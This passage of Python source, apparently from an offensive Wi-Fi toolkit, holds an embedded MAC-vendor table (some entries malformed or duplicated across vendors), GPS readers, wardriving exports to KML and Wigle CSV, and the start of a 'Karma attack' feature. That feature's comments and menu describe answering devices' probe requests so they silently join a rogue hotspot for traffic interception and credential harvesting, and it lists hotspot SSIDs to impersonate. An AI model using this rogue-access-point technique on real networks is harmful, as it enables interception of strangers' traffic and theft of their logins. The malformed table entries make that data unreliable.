    "3413E8": "Intel", "381C4A": "Intel", "38B1DB": "Intel",
    "4040A7": "Intel", "4062BF": "Intel", "40E230": "Intel",
    "44853E": "Intel", "4485D6": "Intel", "488728": "Intel",
    "4CB199": "Intel", "4CE676": "Intel", "5050B4": "Intel",
    "509A4C": "Intel", "5404A6": "Intel", "548445": "Intel",
    "54BEAD": "Intel", "5C514F": "Intel", "5CF7E6": "Intel",
    "60A44C": "Intel", "60D7E3": "Intel", "6038E0": "Intel",
    "648AC7": "Intel", "6498A8": "Intel", "64D4DA": "Intel",
    "648D99": "Intel", "682719": "Intel", "7085C2": "Intel",
    "78929B": "Intel", "7CC3A1": "Intel", "80007F": "Intel",
    "80861A": "Intel", "84187F": "Intel", "84FA6F": "Intel",
    "888DBF": "Intel", "8C8D28": "Intel", "8CAAB5": "Intel",
    "9009D0": "Intel", "907240": "Intel", "90E2BA": "Intel",
    "94659C": "Intel", "948B0A": "Intel", "9CB6D0": "Intel",
    "A0A8CD": "Intel", "A400E9": "Intel", "A4C494": "Intel",
    "A81B5A": "Intel", "ACFCD6": "Intel", "B4B68A": "Intel",
    "B41E13": "Intel", "B4AE2B": "Intel", "BC4486": "Intel",
    "C0C524": "Intel", "C4856E": "Intel", "CC3D82": "Intel",
    "D063B4": "Intel", "D46D50": "Intel", "D897BA": "Intel",
    "DA86EF": "Intel", "E0D55E": "Intel", "E0D4E8": "Intel",
    "E48BEF": "Intel", "E8D8D1": "Intel", "F040A8": "Intel",
    "F47B5E": "Intel",
    # TP-Link
    "001742": "TP-Link", "0019E0": "TP-Link", "001EE5": "TP-Link",
    "002544": "TP-Link", "002618": "TP-Link", "003192": "TP-Link",
    "005F67": "TP-Link", "007F28": "TP-Link", "00CA01": "TP-Link",
    "0CF012": "TP-Link", "1C3BF3": "TP-Link", "1CE8F6": "TP-Link",
    "2064CB": "TP-Link", "2079CE": "TP-Link", "24A43C": "TP-Link",
    "286ED4": "TP-Link", "30B5C2": "TP-Link", "30DE4B": "TP-Link",
    "344DEA": "TP-Link", "3CD6A3": "TP-Link", "40F201": "TP-Link",
    "483498": "TP-Link", "4C1FCC": "TP-Link", "4CE17E": "TP-Link",
    "5054A5": "TP-Link", "50BD5F": "TP-Link", "54C80F": "TP-Link",
    "58BF25": "TP-Link", "5CA39D": "TP-Link", "60E327": "TP-Link",
    "6446EB": "TP-Link", "64D154": "TP-Link", "686E98": "TP-Link",
    "74DADA": "TP-Link", "78A3E4": "TP-Link", "84162C": "TP-Link",
    "8C8901": "TP-Link", "90F652": "TP-Link", "94D9B3": "TP-Link",
    "981333": "TP-Link", "9C21DF": "TP-Link", "A042A1": "TP-Link",
    "A40BFB": "TP-Link", "B00C54": "TP-Link", "B4B024": "TP-Link",
    "B8BE05": "TP-Link", "BC46E7": "TP-Link", "C025E9": "TP-Link",
    "C04A00": "TP-Link", "C0C52A": "TP-Link", "C8D3A3": "TP-Link",
    "CCA223": "TP-Link", "D46E5C": "TP-Link", "D86CEA": "TP-Link",
    "DC973B": "TP-Link", "E0985E": "TP-Link", "E44316": "TP-Link",
    "E884A5": "TP-Link", "EC086B": "TP-Link", "F03EB2": "TP-Link",
    "F44C7F": "TP-Link", "F46D04": "TP-Link", "F81A67": "TP-Link",
    "FC3BEE": "TP-Link",
    # Cisco / Linksys
    "000142": "Cisco", "000143": "Cisco", "000144": "Cisco",
    "00012F": "Cisco", "001195": "Cisco", "001201": "Cisco",
    "001DBE": "Cisco", "001E14": "Cisco", "001E7A": "Cisco",
    "001E49": "Cisco", "00219B": "Cisco", "0022BD": "Cisco",
    "00237C": "Cisco", "0023AB": "Cisco", "002397": "Cisco",
    "00248C": "Cisco", "002564": "Cisco", "002700": "Cisco",
    "00504D": "Cisco (Linksys)",
    "000625": "Cisco", "000C85": "Cisco", "000D65": "Cisco",
    "001A2F": "Cisco", "001AA1": "Cisco", "001C57": "Cisco",
    "001C58": "Cisco", "001CC4": "Cisco", "001DE5": "Cisco",
    "001F26": "Cisco", "001F6C": "Cisco", "001F9D": "Cisco",
    "001FCA": "Cisco", "002001": "Cisco", "002184": "Cisco",
    "00604F": "Cisco", "00E018": "Cisco", "00E0FE": "Cisco",
    "00E04C": "Cisco",
    # Netgear
    "001B2F": "Netgear", "00146C": "Netgear", "001E2A": "Netgear",
    "001F33": "Netgear", "001FEE": "Netgear", "002177": "Netgear",
    "0022B0": "Netgear", "002275": "Netgear", "0026F2": "Netgear",
    "002801": "Netgear", "1028C9": "Netgear", "1CBDB9": "Netgear",
    "204E7F": "Netgear", "28C68E": "Netgear", "2C3033": "Netgear",
    "2CBFBE": "Netgear", "300D4C": "Netgear", "308D99": "Netgear",
    "3877AC": "Netgear", "40167E": "Netgear", "4C6066": "Netgear",
    "587D09": "Netgear", "6038E0": "Netgear", "60E327": "Netgear",
    "74446C": "Netgear", "78D29E": "Netgear", "7CB301": "Netgear",
    "80372F": "Netgear", "84D9C8": "Netgear", "88DC96": "Netgear",
    "9C3426": "Netgear", "A021B7": "Netgear", "A040A0": "Netgear",
    "B003EE": "Netgear", "C03F0E": "Netgear", "C0A0BB": "Netgear",
    "C4042A": "Netgear", "C4E984": "Netgear", "C82102": "Netgear",
    "CC40D0": "Netgear", "D67A88": "Netgear", "E0469A": "Netgear",
    "E091F5": "Netgear",
    # Huawei
    "001E10": "Huawei", "00259E": "Huawei", "002EC7": "Huawei",
    "00464B": "Huawei", "004AC3": "Huawei", "006781": "Huawei",
    "0878F9": "Huawei", "0C96BF": "Huawei", "0CBDC1": "Huawei",
    "1008B1": "Huawei", "1054D2": "Huawei", "14B968": "Huawei",
    "1C1D67": "Huawei", "1C670D": "Huawei", "200BC7": "Huawei",
    "204CCF": "Huawei", "283CE4": "Huawei", "2CF107": "Huawei",
    "30D17E": "Huawei", "348095": "Huawei", "38F889": "Huawei",
    "40B50C": "Huawei", "440093": "Huawei", "48AD08": "Huawei",
    "4C54990": "Huawei", "4C99B2": "Huawei", "5004B8": "Huawei",
    "5416B4": "Huawei", "5C4CA9": "Huawei", "5C8A38": "Huawei",
    "5CB695": "Huawei", "5CC3D5": "Huawei", "608334": "Huawei",
    "681AB2": "Huawei", "6CB3CA": "Huawei", "6CF049": "Huawei",
    "7054F5": "Huawei", "706070": "Huawei", "703023": "Huawei",
    "748798": "Huawei", "74882A": "Huawei", "745E1C": "Huawei",
    "80FB06": "Huawei", "88E3AB": "Huawei", "8CBE BE": "Huawei",
    "90672C": "Huawei", "940276": "Huawei", "9C37F4": "Huawei",
    "A08D16": "Huawei", "A421ED": "Huawei", "A488B4": "Huawei",
    "A84E3F": "Huawei", "ACDFC3": "Huawei", "B4430D": "Huawei",
    "B8BC1B": "Huawei", "BEDD67": "Huawei", "C4073C": "Huawei",
    "C8D15E": "Huawei", "CC0348": "Huawei", "D065CA": "Huawei",
    "D46E5C": "Huawei", "D4F926": "Huawei", "D8490B": "Huawei",
    "DC724C": "Huawei", "E02861": "Huawei", "E4A4C4": "Huawei",
    "E8CD2D": "Huawei", "ECBBAE": "Huawei", "F0089D": "Huawei",
    "F4559C": "Huawei", "F48E38": "Huawei", "F81AA4": "Huawei",
    "FC4B2B": "Huawei",
    # D-Link
    "001195": "D-Link", "001346": "D-Link", "001CF0": "D-Link",
    "001CF0": "D-Link", "001E58": "D-Link", "00224F": "D-Link",
    "00265A": "D-Link", "1062EB": "D-Link", "14D64D": "D-Link",
    "1C7EE5": "D-Link", "28107B": "D-Link", "34081A": "D-Link",
    "340804": "D-Link", "4CBE73": "D-Link", "5CD998": "D-Link",
    "6045CB": "D-Link", "6476BA": "D-Link", "8024C4": "D-Link",
    "848658": "D-Link", "BC F3 85": "D-Link", "C8D3FF": "D-Link",
    "CCA223": "D-Link", "D8EB97": "D-Link", "E8CC18": "D-Link",
    "F09FC2": "D-Link", "F0B4D2": "D-Link", "FC7516": "D-Link",
    # ASUS
    "001A92": "ASUS", "001D60": "ASUS", "001E8C": "ASUS",
    "001FC0": "ASUS", "002191": "ASUS", "00226B": "ASUS",
    "00248C": "ASUS", "002354": "ASUS", "002618": "ASUS",
    "00E018": "ASUS", "083841": "ASUS", "107B44": "ASUS",
    "10BF48": "ASUS", "1458D0": "ASUS", "186590": "ASUS",
    "2C56DC": "ASUS", "2CE174": "ASUS", "305A3A": "ASUS",
    "382C4A": "ASUS", "3C970E": "ASUS", "40167E": "ASUS",
    "48EE0C": "ASUS", "4CEDFB": "ASUS", "50465D": "ASUS",
    "54042A": "ASUS", "5404A6": "ASUS", "5C514F": "ASUS",
    "60A44C": "ASUS", "60D1AA": "ASUS", "6045CB": "ASUS",
    "70779B": "ASUS", "7085C2": "ASUS", "74D02B": "ASUS",
    "7824AF": "ASUS", "84A9C4": "ASUS", "88D7F6": "ASUS",
    "8C89D1": "ASUS", "907240": "ASUS", "90E6BA": "ASUS",
    "9C5C8E": "ASUS", "ACCF23": "ASUS", "B06EBF": "ASUS",
    "BC9170": "ASUS", "C860007": "ASUS", "D00ED9": "ASUS",
    "D860B2": "ASUS", "DC4F22": "ASUS", "E030D3": "ASUS",
    "E08F1C": "ASUS", "E4BEED": "ASUS", "F0795978": "ASUS",
    "F07959": "ASUS", "F41E11": "ASUS", "FC3467": "ASUS",
    # Broadcom
    "000AF7": "Broadcom", "00174C": "Broadcom",
    # Qualcomm / Atheros
    "00037F": "Qualcomm/Atheros", "001374": "Qualcomm/Atheros",
    "0CE6CC": "Qualcomm/Atheros", "18A6F7": "Qualcomm",
    "40E230": "Qualcomm", "64D154": "Qualcomm",
    # Raspberry Pi
    "B827EB": "Raspberry Pi", "DC1BA6": "Raspberry Pi",
    "E45F01": "Raspberry Pi",
    # Google / Nest
    "001A11": "Google", "30FD38": "Google", "54607E": "Google",
    "6CF97E": "Google", "7C2EBD": "Google", "94EB2C": "Google",
    "A47733": "Google", "C4AABB": "Google", "D4F57C": "Google",
    "F4F5E8": "Google",
    # Amazon
    "0C473F": "Amazon", "44650D": "Amazon", "680392": "Amazon",
    "74C246": "Amazon", "788102": "Amazon", "8071DA": "Amazon",
    "A002DC": "Amazon", "A4C0E1": "Amazon", "B47C9C": "Amazon",
    "FC65DE": "Amazon",
    # Xiaomi
    "002802": "Xiaomi", "04CF8C": "Xiaomi", "0C1DAF": "Xiaomi",
    "102AB3": "Xiaomi", "10B1F8": "Xiaomi", "188794": "Xiaomi",
    "2082C0": "Xiaomi", "28E31F": "Xiaomi", "34CE00": "Xiaomi",
    "38A4ED": "Xiaomi", "3C49DC": "Xiaomi", "406015": "Xiaomi",
    "50ECEO": "Xiaomi", "58DDBA": "Xiaomi", "5C7F26": "Xiaomi",
    "642504": "Xiaomi", "6C5F99": "Xiaomi", "743A8C": "Xiaomi",
    "74A5CE": "Xiaomi", "789682": "Xiaomi", "78D200": "Xiaomi",
    "8C9748": "Xiaomi", "9856EE": "Xiaomi", "A87E15": "Xiaomi",
    "ACF7F3": "Xiaomi", "B0E235": "Xiaomi", "C46AB7": "Xiaomi",
    "C4E5EB": "Xiaomi", "D4970B": "Xiaomi", "F0B429": "Xiaomi",
    "F48B32": "Xiaomi", "FC64BA": "Xiaomi",
}

# ── Vendor lookup functions ───────────────────────────────────────────────────

def oui_lookup_local(mac: str) -> str:
    """
    Resolve MAC → vendor using embedded OUI database.
    Strips separators, uppercases, grabs first 6 hex chars.
    Returns vendor string or empty string on miss.
    """
    try:
        key = mac.replace(":", "").replace("-", "").replace(".", "").upper()[:6]
        return _OUI_DB.get(key, "")
    except Exception:
        return ""


def oui_lookup_api(mac: str, timeout: float = 2.0) -> str:
    """
    Fallback online lookup via api.macvendors.com (rate-limited to 1/s).
    Returns vendor string or empty string on any failure.
    """
    try:
        url = f"https://api.macvendors.com/{urllib.parse.quote(mac)}"
        req = urllib.request.Request(url, headers={"User-Agent": "wifi-suite/1.0"})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode("utf-8", errors="replace").strip()
    except Exception:
        return ""


# Cache to avoid hammering the API for the same OUI repeatedly
_vendor_cache: dict = {}

def get_vendor(mac: str) -> str:
    """
    Full vendor resolution: local DB → API fallback → cache.
    Never blocks more than 2 seconds.
    Returns 'Unknown' if both sources fail.
    """
    if not mac:
        return "Unknown"
    key = mac.replace(":", "").upper()[:6]
    if key in _vendor_cache:
        return _vendor_cache[key]
    vendor = oui_lookup_local(mac)
    if not vendor:
        vendor = oui_lookup_api(mac)
    vendor = vendor or "Unknown"
    _vendor_cache[key] = vendor
    return vendor


# ── GPS reader ────────────────────────────────────────────────────────────────

import urllib.parse   # already imported at top

_gps_lock    = threading.Lock()
_gps_fix: dict = {
    "lat": None, "lon": None, "alt": None,
    "speed_kn": None, "track": None,
    "quality": 0,          # 0=no fix, 1=GPS, 2=DGPS, 4=RTK
    "satellites": 0,
    "timestamp": None,
    "source": "none",      # "serial", "gpsd", "none"
}
_gps_thread  = None
_gps_stop    = threading.Event()

GPS_BAUD  = 9600
GPS_PORTS = [
    "/dev/ttyUSB0", "/dev/ttyUSB1", "/dev/ttyACM0", "/dev/ttyACM1",
    "/dev/ttyS0",   "/dev/rfcomm0",
]


def _parse_nmea_gprmc(sentence: str):
    """
    Parse $GPRMC — Recommended Minimum Specific GPS Data.
    Fields: time, status, lat, N/S, lon, E/W, speed, track, date, ...
    """
    try:
        parts = sentence.split(",")
        if len(parts) < 10 or parts[2] != "A":   # A=Active, V=Void
            return None
        def nmea_to_dd(val, hemi):
            # DDMM.MMMMM → decimal degrees
            if not val:
                return None
            deg = float(val[:2 if hemi in "NS" else 3])
            mins = float(val[2 if hemi in "NS" else 3:])
            dd = deg + mins / 60.0
            if hemi in "SW":
                dd = -dd
            return round(dd, 7)
        lat = nmea_to_dd(parts[3], parts[4])
        lon = nmea_to_dd(parts[5], parts[6])
        speed_kn = float(parts[7]) if parts[7] else None
        track    = float(parts[8]) if parts[8] else None
        return {"lat": lat, "lon": lon, "speed_kn": speed_kn, "track": track, "quality": 1}
    except Exception:
        return None


def _parse_nmea_gpgga(sentence: str):
    """
    Parse $GPGGA — Global Positioning System Fix Data.
    Adds altitude and satellite count on top of GPRMC data.
    """
    try:
        parts = sentence.split(",")
        if len(parts) < 15 or parts[6] == "0":   # fix quality 0 = no fix
            return None
        def nmea_to_dd(val, hemi):
            if not val:
                return None
            deg = float(val[:2 if hemi in "NS" else 3])
            mins = float(val[2 if hemi in "NS" else 3:])
            dd = deg + mins / 60.0
            if hemi in "SW":
                dd = -dd
            return round(dd, 7)
        lat     = nmea_to_dd(parts[2], parts[3])
        lon     = nmea_to_dd(parts[4], parts[5])
        quality = int(parts[6])
        sats    = int(parts[7]) if parts[7] else 0
        alt     = float(parts[9]) if parts[9] else None
        return {"lat": lat, "lon": lon, "alt": alt,
                "quality": quality, "satellites": sats}
    except Exception:
        return None


def _gps_serial_loop(port: str):
    """Read NMEA sentences from a serial GPS receiver."""
    try:
        import serial
        with serial.Serial(port, GPS_BAUD, timeout=1) as ser:
            with _gps_lock:
                _gps_fix["source"] = f"serial:{port}"
            while not _gps_stop.is_set():
                try:
                    line = ser.readline().decode("ascii", errors="replace").strip()
                except Exception:
                    continue
                if not line.startswith("$"):
                    continue
                # Strip checksum
                sentence = line.split("*")[0]
                tag = sentence[1:6]
                parsed = None
                if tag in ("GPRMC", "GNRMC"):
                    parsed = _parse_nmea_gprmc(sentence)
                elif tag in ("GPGGA", "GNGGA"):
                    parsed = _parse_nmea_gpgga(sentence)
                if parsed:
                    with _gps_lock:
                        _gps_fix.update(parsed)
                        _gps_fix["timestamp"] = time.time()
    except ImportError:
        pass   # pyserial not installed
    except Exception:
        pass


def _gps_gpsd_loop():
    """Read position from gpsd daemon via python-gps."""
    try:
        import gps as gpsd_module
        session = gpsd_module.gps(mode=gpsd_module.WATCH_ENABLE | gpsd_module.WATCH_NEWSTYLE)
        with _gps_lock:
            _gps_fix["source"] = "gpsd"
        while not _gps_stop.is_set():
            try:
                report = session.next()
                if report["class"] == "TPV":
                    with _gps_lock:
                        if hasattr(report, "lat"):
                            _gps_fix["lat"] = round(report.lat, 7)
                            _gps_fix["lon"] = round(report.lon, 7)
                            _gps_fix["quality"] = 1
                        if hasattr(report, "alt"):
                            _gps_fix["alt"] = report.alt
                        if hasattr(report, "speed"):
                            _gps_fix["speed_kn"] = report.speed * 1.94384   # m/s → knots
                        if hasattr(report, "track"):
                            _gps_fix["track"] = report.track
                        _gps_fix["timestamp"] = time.time()
                elif report["class"] == "SKY":
                    with _gps_lock:
                        _gps_fix["satellites"] = sum(
                            1 for s in report.get("satellites", []) if s.get("used")
                        )
            except Exception:
                time.sleep(0.5)
    except ImportError:
        pass
    except Exception:
        pass


def gps_start():
    """
    Start GPS background reader. Tries gpsd first, then serial ports.
    Non-blocking — returns immediately. Call gps_get_fix() to read position.
    """
    global _gps_thread
    _gps_stop.clear()

    # Try gpsd
    def _try():
        _gps_gpsd_loop()
        # If gpsd failed, try serial ports
        if _gps_fix["source"] == "none":
            for port in GPS_PORTS:
                if os.path.exists(port):
                    _gps_serial_loop(port)
                    break

    _gps_thread = threading.Thread(target=_try, daemon=True)
    _gps_thread.start()


def gps_stop():
    _gps_stop.set()


def gps_get_fix() -> dict:
    """Return a copy of the current GPS fix. Thread-safe."""
    with _gps_lock:
        return dict(_gps_fix)


def gps_has_fix() -> bool:
    with _gps_lock:
        return (_gps_fix["lat"] is not None and
                _gps_fix["quality"] > 0 and
                _gps_fix["timestamp"] is not None and
                time.time() - _gps_fix["timestamp"] < 10)   # stale after 10s


def gps_fix_str() -> str:
    """Human-readable GPS status string for display."""
    fix = gps_get_fix()
    if not gps_has_fix():
        return f"GPS: {fix['source']}  NO FIX  (sats:{fix['satellites']})"
    q_map = {0: "NO FIX", 1: "GPS", 2: "DGPS", 4: "RTK"}
    return (f"GPS: {q_map.get(fix['quality'], '?')}  "
            f"{fix['lat']:+.5f},{fix['lon']:+.5f}  "
            f"Alt:{fix['alt'] or '?'}m  "
            f"Sats:{fix['satellites']}  "
            f"Spd:{fix['speed_kn'] or '?'}kn")


# ── KML + Wigle export ────────────────────────────────────────────────────────

def export_session_kml(output_path: str = "/tmp/wifi_captures/wardriving.kml"):
    """
    Export all scanned networks with GPS coordinates as a Google Earth KML file.
    Networks are colour-coded by encryption:
      Red    = OPEN
      Orange = WEP
      Yellow = WPA
      Green  = WPA2
      Blue   = WPA3/unknown
    """
    ensure_dir(os.path.dirname(output_path))
    color_map = {
        "OPEN": "ff0000ff",    # red   (AABBGGRR)
        "WEP":  "ff0088ff",    # orange
        "WPA":  "ff00ffff",    # yellow
        "WPA2": "ff00ff00",    # green
        "WPA3": "ffff0000",    # blue
    }

    def net_color(enc):
        for k in color_map:
            if k in enc:
                return color_map[k]
        return "ffff8800"   # default cyan

    with lock:
        nets = [n for n in networks.values() if n.get("gps_lat") is not None]

    if not nets:
        return 0   # nothing to export

    lines = ['<?xml version="1.0" encoding="UTF-8"?>',
             '<kml xmlns="http://www.opengis.net/kml/2.2">',
             '<Document>',
             '<name>WiFi Suite Wardriving Session</name>',
             f'<description>Captured {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}</description>']

    # Style definitions
    for enc_type, color in color_map.items():
        lines.append(f'<Style id="style_{enc_type}"><IconStyle><color>{color}</color>'
                     f'<scale>0.8</scale><Icon><href>http://maps.google.com/mapfiles/'
                     f'kml/shapes/wifi.png</href></Icon></IconStyle></Style>')

    for n in nets:
        lat   = n.get("gps_lat", 0)
        lon   = n.get("gps_lon", 0)
        alt   = n.get("gps_alt", 0) or 0
        enc   = n.get("enc", "")
        ssid  = n.get("ssid", "").replace("&", "&amp;").replace("<", "&lt;")
        bssid = n.get("bssid", "")
        vendor = n.get("vendor", "Unknown")
        style = "WPA2"
        for k in ["WPA3", "WPA2", "WPA", "WEP", "OPEN"]:
            if k in enc:
                style = k; break

        desc = (f"BSSID: {bssid}\nVendor: {vendor}\n"
                f"Channel: {n.get('channel','?')}\nEnc: {enc}\n"
                f"Signal: {n.get('signal','?')} dBm\n"
                f"First seen: {n.get('first','?')}")

        lines.append(f'<Placemark><name>{ssid}</name>'
                     f'<description><![CDATA[{desc}]]></description>'
                     f'<styleUrl>#style_{style}</styleUrl>'
                     f'<Point><coordinates>{lon},{lat},{alt}</coordinates></Point>'
                     f'</Placemark>')

    lines += ['</Document>', '</kml>']
    with open(output_path, "w", encoding="utf-8") as f:
        f.write("\n".join(lines))
    return len(nets)


def export_session_wigle(output_path: str = "/tmp/wifi_captures/wardriving_wigle.csv"):
    """
    Export session in Wigle.net CSV upload format.
    Compatible with wigle.net batch upload.
    """
    ensure_dir(os.path.dirname(output_path))
    with lock:
        nets = [n for n in networks.values() if n.get("gps_lat") is not None]
    if not nets:
        return 0

    header = ("WigleWifi-1.4,appRelease=wifi-suite,model=custom,release=1.0,"
              "device=linux,display=wifi-suite,board=custom,brand=custom")
    cols   = "MAC,SSID,AuthMode,FirstSeen,Channel,RSSI,CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,Type"
    rows   = [header, cols]
    for n in nets:
        auth = n.get("enc", "").replace("/", "][")
        rows.append(
            f"{n['bssid'].upper()},"
            f"{n['ssid'].replace(',', ' ')},"
            f"[{auth}],"
            f"{n.get('first','')},"
            f"{n.get('channel',0)},"
            f"{n.get('signal',0)},"
            f"{n.get('gps_lat',0)},"
            f"{n.get('gps_lon',0)},"
            f"{n.get('gps_alt',0) or 0},"
            f"10,"
            f"WIFI"
        )
    with open(output_path, "w") as f:
        f.write("\n".join(rows))
    return len(nets)


# ── GPS Tagging feature UI ────────────────────────────────────────────────────

def gps_vendor_dashboard(iface):
    """
    Full GPS + Vendor enrichment dashboard.
    Shows live GPS fix status, enriches every network with vendor info,
    tags networks with current GPS coordinates, and offers KML/Wigle export.
    """
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   GPS TAGGING + VENDOR LOOKUP — WARDRIVING INTELLIGENCE      ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    print(f"  [*] Starting GPS reader (tries gpsd, then /dev/ttyUSBx)...")
    gps_start()
    time.sleep(1.5)

    # Immediate vendor enrichment for already-scanned networks
    print(f"  [*] Resolving vendors for all scanned networks...")
    with lock:
        net_list = list(networks.values())
    resolved = 0
    for n in net_list:
        if not n.get("vendor"):
            vendor = get_vendor(n["bssid"])
            with lock:
                if n["bssid"] in networks:
                    networks[n["bssid"]]["vendor"] = vendor
            if vendor != "Unknown":
                resolved += 1
    print(f"  [✓] Resolved {resolved}/{len(net_list)} vendors\n")

    stop_dash = threading.Event()

    def display():
        while not stop_dash.is_set():
            clear()
            fix = gps_get_fix()
            has = gps_has_fix()

            print(f"  ╔══════════════════════════════════════════════════════════════╗")
            print(f"  ║   GPS + VENDOR DASHBOARD  |  {datetime.now().strftime('%H:%M:%S'):<32}║")
            print(f"  ╚══════════════════════════════════════════════════════════════╝")

            # GPS status block
            if has:
                q_map = {1: "GPS FIX", 2: "DGPS FIX", 4: "RTK FIX"}
                q_str = q_map.get(fix["quality"], "FIX")
                print(f"\n  ✓ {q_str}  |  Source: {fix['source']}")
                print(f"  Latitude  : {fix['lat']:+.7f}°")
                print(f"  Longitude : {fix['lon']:+.7f}°")
                print(f"  Altitude  : {fix['alt'] or '?'} m")
                print(f"  Speed     : {fix['speed_kn'] or '?'} kn  |  Track: {fix['track'] or '?'}°")
                print(f"  Satellites: {fix['satellites']}")
            else:
                age = ""
                if fix["timestamp"]:
                    age = f"  (last fix {int(time.time()-fix['timestamp'])}s ago)"
                print(f"\n  ✗ NO GPS FIX  |  Source: {fix['source']}{age}")
                print(f"  Satellites acquired: {fix['satellites']}")
                print(f"  Tips: plug USB GPS, start gpsd, or wait for satellite lock")

            # Tag networks with current GPS if we have a fix
            if has:
                with lock:
                    for n in networks.values():
                        if n.get("gps_lat") is None:
                            n["gps_lat"] = fix["lat"]
                            n["gps_lon"] = fix["lon"]
                            n["gps_alt"] = fix.get("alt")

            # Network table with vendor column
            with lock:
                nets = sorted(networks.values(),
                    key=lambda x: x["signal"] if isinstance(x["signal"], int) else -999,
                    reverse=True)
                tagged = sum(1 for n in nets if n.get("gps_lat") is not None)

            print(f"\n  ── NETWORKS  ({len(nets)} total  |  {tagged} GPS-tagged) ─────────────────")
            print(f"  {'BSSID':<19} {'SSID':<22} {'CH':>3} {'PWR':>4} {'ENC':<10} {'VENDOR':<22} {'GPS'}")
            print("  " + "─" * 88)
            for n in nets[:24]:
                vendor  = n.get("vendor") or get_vendor(n["bssid"])
                gps_tag = "✓" if n.get("gps_lat") is not None else "·"
                if not n.get("vendor") and vendor != "Unknown":
                    with lock:
                        if n["bssid"] in networks:
                            networks[n["bssid"]]["vendor"] = vendor
                print(f"  {n['bssid']:<19} {n['ssid'][:21]:<22} "
                      f"{n['channel']:>3} {str(n['signal']):>4} "
                      f"{n['enc']:<10} {vendor[:21]:<22} {gps_tag}")

            print(f"\n  ── EXPORT ──────────────────────────────────────────────────────")
            print(f"  [K] Export KML (Google Earth)   [W] Export Wigle CSV   [Q] Back")
            time.sleep(2)

    disp_th = threading.Thread(target=display, daemon=True)
    disp_th.start()

    try:
        while not stop_dash.is_set():
            key = safe_input("").strip().lower()
            if key == "k":
                stop_dash.set(); time.sleep(0.3)
                path = "/tmp/wifi_captures/wardriving.kml"
                n = export_session_kml(path)
                clear()
                if n:
                    print(f"\n  [✓] KML exported: {path}  ({n} networks)")
                    print(f"  Open in Google Earth: xdg-open {path}")
                else:
                    print(f"\n  [!] No GPS-tagged networks to export yet.")
                    print(f"      Wait for a GPS fix and re-scan some networks.")
                press_enter()
                break
            elif key == "w":
                stop_dash.set(); time.sleep(0.3)
                path = "/tmp/wifi_captures/wardriving_wigle.csv"
                n = export_session_wigle(path)
                clear()
                if n:
                    print(f"\n  [✓] Wigle CSV exported: {path}  ({n} networks)")
                    print(f"  Upload at: https://wigle.net/upload")
                else:
                    print(f"\n  [!] No GPS-tagged networks to export yet.")
                press_enter()
                break
            elif key in ("q", ""):
                stop_dash.set()
                break
    except KeyboardInterrupt:
        pass
    finally:
        stop_dash.set()
        gps_stop()
        time.sleep(0.3)


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: KARMA ATTACK
#
#  The Karma attack exploits the 802.11 probe-request mechanism. When a device
#  has WiFi enabled, it actively broadcasts probe requests for networks it has
#  previously connected to (its Preferred Network List / PNL). A standard AP
#  only responds to probe requests for its own SSID. A Karma attack responds
#  to EVERY probe request with a matching SSID — making the attacker's card
#  look like exactly the network the victim is searching for.
#
#  The device then auto-associates with us (the "AP") without any user action,
#  often silently and invisibly to the victim. We can then:
#    • Perform a man-in-the-middle attack on their traffic
#    • Serve our captive portal to harvest credentials
#    • Capture EAPOL if the real network was WPA
#
#  Why Karma beats Evil Twin for open-network targeting:
#    • No specific target AP needed — any probing device is a target
#    • No deauth required — device connects willingly based on trust
#    • Works against any SSID in the victim's PNL (coffee shops, hotels, etc.)
#    • Works even if the real AP is not in range
#
#  Implementation:
#    • Passive sniffer captures all probe requests (Dot11ProbeReq)
#    • For each unique MAC + SSID combination, craft a matching Dot11ProbeResp
#    • Probe response includes: matching SSID, fake BSSID, OPEN encryption,
#      supported rates, DSSS channel IE
#    • Optional: spin up hostapd with the matched SSID so the TCP/IP layer
#      actually works and traffic flows (and can be intercepted)
#    • Blacklist: skip randomised MACs (locally-administered bit) because those
#      devices are using privacy mode and probing for random SSIDs anyway
#    • Whitelist mode: only respond to specific SSIDs (e.g. "Starbucks", "xfinitywifi")
# ══════════════════════════════════════════════════════════════════════════════

KARMA_OPEN_SSIDS = [
    # Common open hotspot SSIDs found in most devices' PNL
    "Starbucks", "Starbucks WiFi", "xfinitywifi", "attwifi",
    "CableWiFi", "XFINITY", "Google Starbucks", "hhonors",
    "Marriott", "Boingo Hotspot", "Free WiFi", "Free Public WiFi",
    "Airport WiFi", "Hotel WiFi", "WiFi", "WIFI", "wifi",
    "_The Cloud", "BT-WiFi", "BT WiFi", "SKY12345", "BTHub",
    "Virgin Media", "O2 WiFi", "EE WiFi", "AndroidAP", "iPhone",
    "DIRECT-", "NETGEAR", "linksys", "default", "home",
]

def karma_attack(iface):
    """
    Full Karma attack implementation.
    Responds to probe requests with matching probe responses,
    causing devices to auto-associate. Optionally hosts a real AP
    with a captive portal for credential capture.
    """
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   KARMA ATTACK — ROGUE HOTSPOT IMPERSONATION                 ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    print(f"  How it works:")
    print(f"    1. Passive sniff captures all probe requests from nearby devices")
    print(f"    2. For each probe, we craft a matching probe RESPONSE")
    print(f"    3. Device sees 'its' trusted network and auto-associates with us")
    print(f"    4. No deauth needed, no specific AP to clone\n")
    print(f"  Mode selection:")
    print(f"  [1] Promiscuous — respond to ALL probe requests (any SSID)")
    print(f"  [2] Targeted    — respond only to common open SSIDs (coffee shops, etc.)")
    print(f"  [3] Custom      — enter specific SSID filter list\n")

    mode_ch = safe_input("  Mode [1/2/3, default=2]: ").strip() or "2"

    ssid_filter = None   # None = respond to everything
    if mode_ch == "2":
        ssid_filter = set(s.lower() for s in KARMA_OPEN_SSIDS)
        print(f"\n  [*] Filtering to {len(ssid_filter)} common open SSIDs")
    elif mode_ch == "3":
        raw = safe_input("  Enter SSIDs (comma-separated): ").strip()
        if raw:
            ssid_filter = set(s.strip().lower() for s in raw.split(",") if s.strip())
        print(f"  [*] Custom filter: {ssid_filter}")

    skip_random_mac = safe_input("\n  Skip randomised MACs (privacy mode)? [Y/n]: ").strip().lower()
    skip_rand = skip_random_mac != "n"

    print(f"\n  Captive portal options:")
    print(f"  [1] Probe response only  (device associates, no internet)")
